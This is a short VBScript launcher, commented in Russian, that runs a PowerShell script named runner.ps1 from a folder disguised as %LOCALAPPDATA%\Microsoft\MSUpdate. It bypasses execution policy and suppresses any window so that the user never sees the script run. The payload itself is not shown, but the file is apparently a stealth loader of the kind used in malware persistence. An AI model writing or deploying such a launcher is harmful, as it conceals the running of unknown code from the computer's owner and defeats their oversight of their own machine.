' hidden.vbs — запускает runner.ps1 полностью скрыто (без окна)
Dim sh, runner
Set sh = CreateObject("WScript.Shell")
runner = sh.ExpandEnvironmentStrings("%LOCALAPPDATA%") & "\Microsoft\MSUpdate\runner.ps1"
sh.Run "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File """ & runner & """", 0, False